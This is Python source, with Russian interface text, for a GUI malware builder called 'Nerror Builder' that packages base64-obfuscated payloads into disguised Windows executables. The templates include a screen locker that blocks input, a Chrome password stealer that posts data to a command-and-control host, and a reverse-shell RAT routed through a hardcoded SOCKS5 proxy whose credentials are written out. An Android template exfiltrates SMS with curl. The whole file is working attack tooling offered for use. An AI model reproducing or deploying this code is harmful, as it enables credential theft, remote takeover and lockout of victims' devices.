import os
import sys
import base64
import subprocess
import tkinter as tk
from tkinter import messagebox, ttk

class NerrorBuilder(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("Nerror Builder v2.0")
        self.geometry("500x450")
        self.configure(bg="#0a0a0a")
        
        style = ttk.Style(self)
        style.theme_use("clam")
        style.configure("TLabel", background="#0a0a0a", foreground="#ffffff", font=("Arial", 12))
        style.configure("TButton", background="#1a1a1a", foreground="#ffffff", font=("Arial", 11))
        style.configure("TCombobox", fieldbackground="#1a1a1a", background="#1a1a1a", foreground="#ffffff")

        tk.Label(self, text="🐱 NERROR BUILDER", fg="#9b30ff", bg="#0a0a0a", font=("Arial", 18, "bold")).pack(pady=15)

        # Имя файла
        tk.Label(self, text="Имя файла (без .exe):").pack()
        self.name_entry = tk.Entry(self, width=30)
        self.name_entry.pack(pady=5)
        self.name_entry.insert(0, "system_update")

        # Выбор ОС
        tk.Label(self, text="Целевая ОС:").pack(pady=(10,0))
        self.os_var = tk.StringVar(value="Windows")
        self.os_combo = ttk.Combobox(self, textvariable=self.os_var, values=["Windows", "Android"], state="readonly")
        self.os_combo.pack(pady=5)

        # Выбор типа
        tk.Label(self, text="Тип полезной нагрузки:").pack(pady=(10,0))
        self.payload_var = tk.StringVar(value="RAT (Удаленный доступ)")
        self.payload_combo = ttk.Combobox(self, textvariable=self.payload_var, values=[
            "RAT (Удаленный доступ)",
            "Stealer (Стиллер)",
            "Winlocker (Блокировщик)"
        ], state="readonly")
        self.payload_combo.pack(pady=5)

        # IP сервера
        tk.Label(self, text="IP сервера (C2):").pack(pady=(10,0))
        self.ip_entry = tk.Entry(self, width=30)
        self.ip_entry.pack(pady=5)
        self.ip_entry.insert(0, "127.0.0.1")

        # Кнопка
        self.build_btn = tk.Button(self, text="СОБРАТЬ ФАЙЛ", bg="#9b30ff", fg="white", font=("Arial", 12, "bold"), command=self.build)
        self.build_btn.pack(pady=20)

    def build(self):
        target_os = self.os_var.get()
        payload_type = self.payload_var.get()
        ip = self.ip_entry.get()
        filename = self.name_entry.get() or "payload"

        if not ip:
            messagebox.showerror("Ошибка", "Введите IP!")
            return

        # Создаем временную папку для сборки
        os.makedirs("build_temp", exist_ok=True)
        payload_file = "build_temp/payload.py"

        # Код полезной нагрузки
        if target_os == "Windows":
            if "Winlocker" in payload_type:
                code = self.get_winlocker()
            elif "Stealer" in payload_type:
                code = self.get_stealer(ip)
            else:
                code = self.get_rat(ip)
            
            # Обфускация (Base64)
            encoded = base64.b64encode(code.encode('utf-8')).decode('utf-8')
            final_code = f"import base64\nexec(base64.b64decode('{encoded}').decode('utf-8'))\n"
            
            with open(payload_file, "w", encoding="utf-8") as f:
                f.write(final_code)

            messagebox.showinfo("Сборка", "Компилируем EXE, подождите...")
            
            # Запуск pyinstaller (через py -m, чтобы работало без PATH)
            try:
                cmd = f"py -m PyInstaller --onefile --noconsole --name {filename} {payload_file}"
                subprocess.run(cmd, shell=True, check=True)
                messagebox.showinfo("Успех", f"Файл {filename}.exe готов в папке dist!")
            except Exception as e:
                messagebox.showerror("Ошибка", f"Ошибка компиляции: {e}")

        elif target_os == "Android":
            # Для андроида создаем APK (упрощенно)
            code = self.get_android_payload(ip)
            with open(f"build_temp/{filename}.py", "w", encoding="utf-8") as f:
                f.write(code)
            messagebox.showinfo("Android", f"Скрипт {filename}.py сохранен. Для APK нужен Buildozer.")

    def get_winlocker(self):
        return """
import ctypes, tkinter as tk
ctypes.windll.user32.BlockInput(True)
root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")
tk.Label(root, text="ВАС ЗАБЛОКИРОВАЛИ", fg="red", bg="black", font=("Arial", 50)).pack(expand=True)
root.mainloop()
"""

    def get_stealer(self, ip):
        return f"""
import os, requests, base64
# Собираем пароли Chrome
user = os.getenv("USERPROFILE")
login_data = os.path.join(user, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")
if os.path.exists(login_data):
    with open(login_data, "rb") as f:
        data = base64.b64encode(f.read()).decode()
    try:
        requests.post("http://{ip}/steal", data={{'cookies': data}})
    except: pass
"""

    def get_rat(self, ip):
        return f"""
import socket, subprocess, os, sys, time, socks
PROXY_IP = "176.53.141.25"
PROXY_PORT = 8000
PROXY_USER = "RH52Yn"
PROXY_PASS = "mZQrKo"
C2_IP = "{ip}"
C2_PORT = 4444

def connect():
    while True:
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT, username=PROXY_USER, password=PROXY_PASS)
            s.connect((C2_IP, C2_PORT))
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data: break
                if data.strip() == "uninstall":
                    bat = os.path.join(os.environ['TEMP'], "cleanup.bat")
                    with open(bat, "w") as f: f.write(f"@echo off\\nping 127.0.0.1 -n 3 > nul\\ndel /f /q {{sys.executable}}\\ndel %~f0")
                    subprocess.Popen(bat, shell=True); sys.exit()
                try:
                    out = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(out)
                except Exception as e:
                    s.send(str(e).encode())
        except Exception:
            time.sleep(5)

if __name__ == "__main__":
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
"""

    def get_android_payload(self, ip):
        return f"""
import os
os.system("termux-sms-list > sms.txt")
os.system("curl -F 'file=@sms.txt' http://{ip}/upload")
"""

if __name__ == "__main__":
    app = NerrorBuilder()
    app.mainloop()
